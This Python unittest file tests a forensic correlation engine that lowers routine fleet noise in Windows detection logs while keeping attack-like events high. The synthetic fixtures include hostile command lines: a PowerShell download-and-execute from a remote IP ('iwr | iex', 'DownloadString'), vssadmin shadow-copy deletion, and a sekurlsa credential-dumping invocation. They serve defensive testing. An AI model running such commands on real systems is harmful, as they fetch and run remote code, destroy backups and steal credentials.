"""Routine noise on a big case (night triage of a 69-host case, fixes 1-6).

Each item has a benign shape that must stop over-claiming and an attack shape that must
still be found:

  1  a burst is high only while a high detection in its span is still high after the
     weighting pass: a member the fleet routine lowered no longer makes it high.
  2  routine MEDIUMS fold: one row per (host, rule, object) on many days; a medium on a
     few days (a hands-on session) stays its own row.
  3  the routine object reads a service install's or group change's own fields, blanks
     the host's own name (quoted values are arguments and stay).
  4  one record, one row: a 7045 + 4697 pair of one service install, the same process
     start seen by two detectors, and a console host started by a detected process.
  5  "the same event" only within one event kind.
  6  a recurring routine present from the start of the host's logs is lowered one step;
     one that starts mid-way keeps its severity.

Synthetic hosts, users and paths only.
"""
import datetime
import os
import sys
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import correlate  # noqa: E402
from services.fusion.mappers.agentic import map_agentic  # noqa: E402
from services.fusion.schema import Entity, Finding, FusionGraph  # noqa: E402

HAY = "Windows.Hayabusa.Rules"
EVTX = "DetectRaptor.Windows.Detection.Evtx"
WIN = {"start": "2016-01-01T00:00:00Z", "end": None}
D0 = datetime.datetime(2026, 3, 1, tzinfo=datetime.timezone.utc)


def at(day, hour=2, minute=0, second=0):
    return (D0 + datetime.timedelta(days=day - 1, hours=hour, minutes=minute, seconds=second)
            ).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def host(i):
    return {"_hostname": f"WS{i:02d}", "_client_id": f"C.{i}"}


def hay(title, ts, details, h=1, level="high", rec=1, eid=1, channel="Microsoft-Windows-Sysmon/Operational"):
    return {"Title": title, "Level": level, "Channel": channel, "EID": eid, "Computer": f"WS{h:02d}",
            "Timestamp": ts, "RecordID": rec, "Details": details, **host(h)}


def evtx(rule, ts, cmd, h=1, parent=None, proc=None):
    data = {"NewProcessName": proc or cmd.split(" ")[0], "CommandLine": cmd}
    if parent:
        data["ParentProcessName"] = parent
    return {"EventTime": ts, "Computer": f"WS{h:02d}", "Channel": "Security", "EventID": 4688,
            "Detection": {"Name": rule}, "EventData": data,
            "Message": "A new process has been created.", **host(h)}


def fuse(data, window=None):
    ents, rels = map_agentic(data, run_id="r1")
    return correlate.assemble("c", [(ents, rels)], ["r1"], min_severity="medium", window=window)


def titled(g, text, host_name=None):
    return [f for f in g.findings if text in f.title and (host_name is None or host_name in f.title)]


ROUTINE = "Script Interpreter Execution From Suspicious Folder"
ROUTINE_CMD = r"Cmdline: powershell.exe -ExecutionPolicy Bypass -File C:\ProgramData\Agent\run{n}.ps1 ¦ Proc: C:\Windows\System32\powershell.exe"
BURST_TITLES = ("Suspicious PowerShell Invocation", "Security Eventlog Cleared", "LSASS Memory Access")


def routine_rows(hosts, days, hour=2):
    return [hay(ROUTINE, at(d, hour), ROUTINE_CMD.format(n=f"{h}{d}"), h=h, rec=h * 1000 + d)
            for h in hosts for d in days]


def burst_rows(h, day, rec0=500):
    # 01:59, 02:01, 02:03: the routine's 02:00 run sits inside the burst's span
    return [hay(t, at(day, 1, 59 + 2 * i), f"Cmdline: tool{i}.exe -q", h=h, level="medium",
                rec=rec0 + h * 10 + i) for i, t in enumerate(BURST_TITLES)]


class BurstAfterWeighting(unittest.TestCase):                              # fix 1
    def _bursts(self, g):
        return [f for f in g.findings if f.title.startswith("Burst of")]

    def test_a_burst_high_only_through_a_fleet_routine_row_is_medium(self):
        g = fuse({HAY: routine_rows(range(1, 13), (1, 2, 3, 4)) + burst_rows(1, 2)}, window=WIN)
        self.assertTrue(all(f.severity == "medium" for f in titled(g, ROUTINE)))
        (b,) = self._bursts(g)
        self.assertEqual(("medium", "medium"), (b.severity, b.confidence), b.summary)
        self.assertEqual("high", b.lowered_by["from"])
        self.assertIn("lowered as routine", b.summary)

    def test_a_burst_around_a_real_high_detection_stays_high(self):
        attack = hay("Credential Dumping Tool Execution", at(2, 2, 2, 30),
                     r"Cmdline: C:\Users\Public\x.exe sekurlsa ¦ Proc: C:\Users\Public\x.exe", h=1, rec=9999)
        g = fuse({HAY: routine_rows(range(1, 13), (1, 2, 3, 4)) + burst_rows(1, 2) + [attack]}, window=WIN)
        (b,) = self._bursts(g)
        self.assertEqual("high", b.severity)
        self.assertIsNone(b.lowered_by)

    def test_a_recurring_burst_follows_too(self):
        # days 5-8: mid-way through the host's logs, so the routine fold keeps it high (fix 6)
        rows = routine_rows(range(1, 13), range(1, 9)) + [r for d in (5, 6, 7, 8) for r in burst_rows(1, d, rec0=600 + d * 100)]
        g = fuse({HAY: rows}, window=WIN)
        (b,) = [f for f in g.findings if f.title.startswith("Burst")]
        self.assertIn("recurring daily", b.title)
        self.assertEqual(("medium", "burst-routine-high"), (b.severity, b.lowered_by["rule"]))

    def test_a_fleet_burst_row_and_its_parts_follow(self):
        rows = routine_rows(range(1, 13), (1, 2, 3, 4)) + [r for h in range(1, 7) for r in burst_rows(h, 2)]
        g = fuse({HAY: rows}, window=WIN)
        (b,) = self._bursts(g)
        self.assertIn("on 6 hosts", b.title)
        self.assertEqual("medium", b.severity)
        self.assertEqual({"medium"}, {p["severity"] for p in b.parts})


MED = "Change PowerShell Policies to an Insecure Level"
MED_CMD = r"Cmdline: powershell.exe -ExecutionPolicy Unrestricted -File C:\ProgramData\Agent\automation_{g}.ps1 ¦ Proc: C:\Windows\System32\powershell.exe"


def med_rows(h, days, cmd=MED_CMD, rec0=0):
    # a different hour each day: not a daily series, a routine all the same
    return [hay(MED, at(d, (d * 5) % 24), cmd.format(g=f"{d:08x}-aaaa-bbbb-cccc-{h:012x}"), h=h,
                level="medium", rec=rec0 + h * 100 + d) for d in days]


def other(h, day, hour=0, rec=77777):
    return hay("Unrelated Rule", at(day, hour), r"Cmdline: C:\Windows\System32\other.exe", h=h,
               level="medium", rec=rec)


class RoutineMediums(unittest.TestCase):                                   # fix 2 (+ fix 6)
    def test_a_medium_on_sixteen_days_of_one_host_is_one_row(self):
        g = fuse({HAY: med_rows(1, range(1, 17)) + [other(1, 1)]})
        (f,) = titled(g, MED)
        self.assertIn("(recurring, 16 days)", f.title)
        self.assertEqual(16, f.occ_count)
        self.assertEqual(("low", "routine-on-host", "medium"),
                         (f.severity, f.lowered_by["rule"], f.lowered_by["from"]))
        self.assertIn("16 days", f.summary)

    def test_a_routine_that_starts_mid_way_is_folded_but_keeps_its_severity(self):
        g = fuse({HAY: med_rows(1, range(21, 37)) + [other(1, 1)]})
        (f,) = titled(g, MED)
        self.assertIn("(recurring, 16 days)", f.title)
        self.assertEqual("medium", f.severity)
        self.assertIn("first appears on", f.summary)

    def test_a_medium_on_a_few_days_stays_its_own_rows(self):
        g = fuse({HAY: med_rows(1, (3, 9)) + [other(1, 1)]})
        rows = titled(g, MED)
        self.assertEqual(["medium", "medium"], [f.severity for f in rows])
        self.assertFalse(any("recurring" in f.title for f in rows))

    def test_a_fleet_medium_is_low_and_folded_per_host_but_another_object_stays(self):
        odd = hay(MED, at(3, 4), r"Cmdline: powershell.exe -ExecutionPolicy Unrestricted -File C:\Users\Public\x.ps1 ¦ Proc: powershell.exe",
                  h=13, level="medium", rec=424242)
        g = fuse({HAY: [r for h in range(1, 13) for r in med_rows(h, (1, 2, 3, 4))] + [odd]})
        fleet = [f for f in titled(g, MED) if "WS13" not in f.title]
        self.assertEqual(12, len(fleet), [f.title for f in fleet])
        self.assertEqual({"low"}, {f.severity for f in fleet})
        self.assertEqual({"fleet-routine"}, {f.lowered_by["rule"] for f in fleet})
        self.assertEqual(["medium"], [f.severity for f in titled(g, MED, "WS13")])


SVC = "Suspicious Service Path"
SVC_SEC = "Service Installed By Unusual Client - Security"


def svc_rows(h, day, name="AgentUpd", build=None, second=0, rec0=0):
    b = build or 21300 + day
    # Windows\Temp, which anyone can write: System32\Drivers spelled %SystemRoot% is an
    # inert trigger the catalogue lowers one step (claim-service-path-is-admin-folder)
    path = rf"%SystemRoot%\Temp\Agent\{b}-{name}Service.exe"
    return [hay(SVC, at(day, 10, 0, second), f"Svc: {name} ¦ Path: {path}", h=h, rec=rec0 + h * 100 + day,
                eid=7045, channel="System"),
            hay(SVC_SEC, at(day, 10, 0, second), f"Svc: {name} ¦ Path: {path} ¦ User: WS{h:02d}$ ¦ "
                f"SvcAcct: LocalSystem ¦ SvcType: 16 ¦ LID: 999", h=h, rec=rec0 + 50000 + h * 100 + day,
                eid=4697, channel="Security")]


class RoutineObject(unittest.TestCase):                                    # fix 3
    def ev(self, details, rec_host="WS01", **attrs):
        return Entity(id="e", type="event", label="x",
                      attrs={"details": details, "recorded_host": rec_host, **attrs})

    def test_a_service_install_and_a_group_change_have_an_object(self):
        a = correlate._routine_object(self.ev(r"Svc: AgentUpd ¦ Path: C:\x\21306-AgentUpdService.exe"))
        b = correlate._routine_object(self.ev(r"Svc: AgentUpd ¦ Path: C:\x\21309-AgentUpdService.exe", "WS02"))
        self.assertIsNotNone(a)
        self.assertEqual(a, b)
        g1 = correlate._routine_object(self.ev("SrcSID: S-1-12-1-111-222-333-444 ¦ TgtGrp: Administrators ¦ LID: 999"))
        g2 = correlate._routine_object(self.ev("SrcSID: S-1-5-21-111-222-333-1105 ¦ TgtGrp: Administrators ¦ LID: 999"))
        self.assertIsNotNone(g1)
        self.assertNotEqual(g1, g2)              # another account is another object

    def test_the_host_name_is_blanked_but_quoted_values_are_kept(self):
        a = correlate._routine_object(self.ev("", "WS01.corp.example", ev_cmdline=r'cmd /c \\WS01\share\x.bat /u:WS01$'))
        b = correlate._routine_object(self.ev("", "WS02.corp.example", ev_cmdline=r'cmd /c \\WS02\share\x.bat /u:WS02$'))
        self.assertEqual(a, b)
        # a quoted value is an argument (a domain, an account, a server): another value is
        # another object (2026-12-15 night reviews; it used to be blanked)
        q1 = correlate._routine_object(self.ev("", ev_cmdline='cli.exe setVariable DomainList ""'))
        q2 = correlate._routine_object(self.ev("", ev_cmdline='cli.exe setVariable DomainList "corp.example"'))
        self.assertNotEqual(q1, q2)
        s1 = correlate._routine_object(self.ev("", ev_cmdline='powershell.exe -c "Get-Date"'))
        s2 = correlate._routine_object(self.ev("", ev_cmdline='powershell.exe -c "iwr http://x/a | iex"'))
        self.assertNotEqual(s1, s2)              # a quoted COMMAND is never blanked

    def test_an_updater_service_on_most_hosts_for_days_is_medium_but_a_one_day_push_stays(self):
        rows = [r for h in range(1, 13) for d in (1, 8, 15) for r in svc_rows(h, d)]
        g = fuse({HAY: rows})
        self.assertEqual({"medium"}, {f.severity for f in titled(g, SVC)})
        rows = [r for h in range(1, 13) for r in svc_rows(h, 1, name="NewSvc")]
        g = fuse({HAY: rows})
        self.assertEqual({"high"}, {f.severity for f in titled(g, SVC)})


class OneRecordOneRow(unittest.TestCase):                                  # fix 4
    def test_a_7045_and_4697_of_one_install_are_one_row(self):
        g = fuse({HAY: svc_rows(1, 1)})
        (f,) = [f for f in g.findings if SVC in f.title or SVC_SEC in f.title]
        self.assertIn("(+1 related)", f.title)
        self.assertIn(SVC_SEC, f.summary)
        self.assertIn(SVC, f.summary)

    def test_two_different_services_stay_two_rows(self):
        rows = svc_rows(1, 1)[:1] + svc_rows(1, 1, name="Other", second=30)[1:]
        g = fuse({HAY: rows})
        self.assertEqual(2, len([f for f in g.findings if SVC in f.title or SVC_SEC in f.title]))

    def test_one_process_start_seen_by_two_detectors_is_one_row(self):
        # A command that really deletes (a "Delete" rule on create/resize is retitled and
        # lowered by the catalogue's claim rules). Both detectors' rows end in ONE row --
        # here the content rule's "Recovery-inhibiting command" row raised in place.
        cmd = r"C:\Windows\System32\vssadmin.exe delete shadows /all /quiet"
        hay_row = hay("Shadow Copies Deletion Using Operating Systems Utilities", at(1, 10, 0, 0),
                      f"Cmdline: {cmd} ¦ Proc: C:\\Windows\\System32\\vssadmin.exe", level="medium",
                      eid=4688, channel="Security")
        g = fuse({HAY: [hay_row], EVTX: [evtx("T1490-Delete Volume Shadow Copies", at(1, 10)[:19] + "Z", cmd)]})
        rows = [f for f in g.findings if "shadow" in f.title.lower() and not f.title.startswith("Lowered by")]
        self.assertEqual(1, len(rows), [f.title for f in rows])
        # a different process at the same second is not absorbed into that row
        g = fuse({HAY: [hay_row], EVTX: [evtx("T1087-Account Discovery", at(1, 10)[:19] + "Z",
                                              r'C:\Windows\System32\net.exe group "domain admins" /domain')]})
        self.assertTrue(any("Account Discovery" in f.title for f in g.findings), [f.title for f in g.findings])

    def test_a_console_host_of_a_detected_process_is_not_its_own_detection(self):
        rule = "T1087-Account Discovery"
        net = r"C:\Windows\System32\net.exe"
        con = r"C:\Windows\System32\conhost.exe"
        g = fuse({EVTX: [evtx(rule, at(1, 10)[:19] + "Z", f'{net} group "domain admins" /domain'),
                         evtx(rule, at(1, 10, 0, 1)[:19] + "Z", rf"\??\{con} 0xffffffff -ForceV1", parent=net, proc=con),
                         # a console host with no detected parent nearby is kept
                         evtx(rule, at(1, 11)[:19] + "Z", rf"\??\{con} 0xffffffff -ForceV1", parent=net, proc=con)]})
        (f,) = titled(g, rule)
        self.assertEqual(2, f.occ_count)


class SameEventKind(unittest.TestCase):                                    # fix 5
    A = "asset:endpoint:C.1"

    def _graph(self, *attrs):
        g = FusionGraph(case_id="c")
        g.upsert(Entity(id=self.A, type="asset", label="WS01"))
        for i, a in enumerate(attrs):
            ts = at(1, 10, 0, 5 * i)
            g.upsert(Entity(id=f"e{i}", type="event", label=f"r{i}", severity="high", first_seen=ts,
                            attrs={"_assets": [self.A], **a}))
            g.add_finding(Finding(id=f"f{i}", title=f"Rule {i} on WS01", severity="high", confidence="medium",
                                  summary="", entity_ids=[f"e{i}"], asset_ids=[self.A], ts=ts, kind="single"))
        correlate._group_simultaneous_detections(g, {f.id: (self.A, "") for f in g.findings})
        return g

    def test_a_snapshot_row_never_joins_a_logged_event(self):
        g = self._graph({"artifact": "Windows.Detection.NamedPipes"},
                        {"artifact": HAY, "channel": "Microsoft-Windows-PowerShell/Operational", "eid_num": "4104"})
        self.assertEqual(2, len(g.findings))

    def test_one_event_kind_still_joins(self):
        ps = {"artifact": HAY, "channel": "Microsoft-Windows-PowerShell/Operational", "eid_num": "4104"}
        self.assertEqual(1, len(self._graph(ps, ps).findings))


DAILY = "Schtasks Creation Or Modification With SYSTEM Privileges"


def daily_rows(days, h=1):
    return [hay(DAILY, at(d, 3), r"Cmdline: schtasks.exe /Create /RU SYSTEM /SC ONCE /TN Agent /TR C:\Program Files\Agent\a.exe",
                h=h, rec=3000 + d) for d in days]


class RoutineFromLogStart(unittest.TestCase):                              # fix 6
    def test_a_daily_routine_from_the_start_of_the_logs_is_lowered_one_step(self):
        g = fuse({HAY: daily_rows(range(1, 6)) + [other(1, 1)]})
        (f,) = titled(g, DAILY)
        self.assertIn("recurring daily", f.title)
        self.assertEqual(("medium", "routine-from-log-start"), (f.severity, f.lowered_by["rule"]))

    def test_only_the_routine_s_own_log_dates_it(self):
        # an Application event weeks older says nothing about when the Sysmon log begins
        old = hay("Old App Rule", at(1, 0), r"Cmdline: C:\x\app.exe", level="medium", rec=88888, channel="Application")
        g = fuse({HAY: daily_rows(range(21, 26)) + [other(1, 21), old]})
        (f,) = titled(g, DAILY)
        self.assertEqual("medium", f.severity)
        # nothing else in its log: not judged, keeps its severity
        g = fuse({HAY: daily_rows(range(21, 26)) + [old]})
        self.assertEqual("high", titled(g, DAILY)[0].severity)

    def test_a_daily_routine_that_starts_mid_way_stays_high(self):
        g = fuse({HAY: daily_rows(range(21, 26)) + [other(1, 1)]})
        (f,) = titled(g, DAILY)
        self.assertIn("recurring daily", f.title)
        self.assertEqual("high", f.severity)
        self.assertIn("first appears on 2026-03-21", f.summary)


WINAPI = "Potential WinAPI Calls Via PowerShell Scripts"
SCRIPT = "".join(f"$h{i} = [Native.Methods]::OpenProcessToken($p, {i}, [ref]$t)\r\n" for i in range(80))


def script_rows(h, day, text=SCRIPT, parts=(1, 2), hour=2):
    """One run of a script Windows logged in two parts, cut at a different place on each
    host (a real case: part 1 of one module ended anywhere from 12,730 to 17,136 chars)."""
    cut = 1500 + 37 * h
    chunks = {1: text[:cut], 2: text[cut:]}
    sbid = f"{h:08x}-0000-0000-0000-{day:012x}"
    return [{**hay(WINAPI, at(day, hour, 0, n), "ScriptBlock: " + chunks[n], h=h, eid=4104,
                   rec=h * 1000 + day * 10 + n, channel="Microsoft-Windows-PowerShell/Operational"),
             "_Event": {"EventData": {"ScriptBlockId": sbid, "MessageNumber": n, "MessageTotal": 2,
                                      "ScriptBlockText": chunks[n]}}}
            for n in parts]


class ScriptInParts(unittest.TestCase):                                    # 2026-12-16 deploy
    """A script logged in parts is judged as the whole script: each part on its own text made
    a script on 69 of 69 hosts 907 objects, and 215 rows high (2026-12-16 re-map)."""

    def fleet(self, extra=(), skip=None):
        rows = [r for h in range(1, 13) for d in (1, 2, 3, 4) if (h, d) != skip
                for r in script_rows(h, d)]
        return fuse({HAY: rows + list(extra)})

    def test_a_script_cut_at_another_place_on_every_host_is_one_fleet_routine(self):
        rows = titled(self.fleet(), WINAPI)
        self.assertTrue(rows)
        self.assertEqual({"medium"}, {f.severity for f in rows}, [f.title for f in rows if f.severity != "medium"])
        self.assertEqual({"fleet-routine"}, {f.lowered_by["rule"] for f in rows})

    def test_parts_read_from_disk_are_put_back_together_too(self):
        # A real case's rows are read from disk (raw_results.Rows), where a part keeps only its
        # hash and row and its text is read back: the case held 632 M chars of parts, and a
        # cap on kept text left it 215 high while the in-memory tests passed (2026-12-16).
        import tempfile
        from services import raw_results
        rows = [r for h in range(1, 13) for d in (1, 2, 3, 4) for r in script_rows(h, d)]
        with tempfile.TemporaryDirectory() as td:
            path = os.path.join(td, "raw_results.json")
            w = raw_results.Writer(path)
            w.rows(HAY, rows)
            w.close()
            ents, rels = map_agentic(raw_results.open_payload(path), run_id="r1")
        g = correlate.assemble("c", [(ents, rels)], ["r1"], min_severity="medium", window=None)
        found = titled(g, WINAPI)
        self.assertTrue(found)
        self.assertEqual({"medium"}, {f.severity for f in found})

    def test_a_line_added_to_the_script_on_one_host_stays_high(self):
        odd = script_rows(5, 3, SCRIPT + "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')\r\n")
        g = self.fleet(extra=odd, skip=(5, 3))
        high = [f for f in titled(g, WINAPI) if f.severity == "high"]
        self.assertEqual(["WS05"], [f.title.rsplit(" on ", 1)[1] for f in high])
        self.assertEqual(at(3)[:10], high[0].ts[:10])

    def test_a_script_with_a_part_missing_is_never_judged_as_the_whole(self):
        g = self.fleet(extra=script_rows(6, 2, parts=(1,)), skip=(6, 2))
        high = [f for f in titled(g, WINAPI) if f.severity == "high"]
        self.assertEqual(["WS06"], [f.title.rsplit(" on ", 1)[1] for f in high])

    def test_two_conflicting_copies_of_a_part_are_never_judged(self):
        bad = script_rows(7, 2)
        bad[1] = {**bad[1], "Details": bad[1]["Details"] + "Start-Process x.exe",
                  "_Event": {"EventData": {**bad[1]["_Event"]["EventData"],
                                           "ScriptBlockText": bad[1]["_Event"]["EventData"]["ScriptBlockText"] + "Start-Process x.exe"}},
                  "RecordID": 999999}
        g = self.fleet(extra=bad)
        high = [f for f in titled(g, WINAPI) if f.severity == "high"]
        self.assertEqual(["WS07"], [f.title.rsplit(" on ", 1)[1] for f in high])


class FleetRoutinePerObject(unittest.TestCase):                            # 2026-12-16 deploy
    def test_a_row_holding_two_fleet_routines_is_lowered(self):
        # Hosts 1-6 run scripts A and B a minute apart (one episode: objects A and B), hosts
        # 7-12 eight hours apart (an episode each). Counted per SET of objects, "A and B" was
        # on 6 of 12 hosts and stayed high; each object is on all 12.
        a = r"Cmdline: powershell.exe -ExecutionPolicy Bypass -File C:\ProgramData\Agent\inventory.ps1 ¦ Proc: C:\Windows\System32\powershell.exe"
        b = r"Cmdline: powershell.exe -ExecutionPolicy Bypass -File C:\ProgramData\Agent\patching.ps1 ¦ Proc: C:\Windows\System32\powershell.exe"
        rows = [r for h in range(1, 13) for d in (1, 2, 3, 4)
                # a different hour each day: not a daily series (med_rows)
                for r in (hay(ROUTINE, at(d, d * 5 % 24), a, h=h, rec=h * 1000 + d),
                          hay(ROUTINE, at(d, d * 5 % 24, 1) if h <= 6 else at(d, d * 5 % 24 + 8), b,
                              h=h, rec=h * 1000 + 500 + d))]
        rows_ = titled(fuse({HAY: rows}), ROUTINE)
        self.assertTrue(rows_)
        self.assertEqual({"medium"}, {f.severity for f in rows_}, [f.title for f in rows_ if f.severity != "medium"])




if __name__ == "__main__":
    unittest.main()
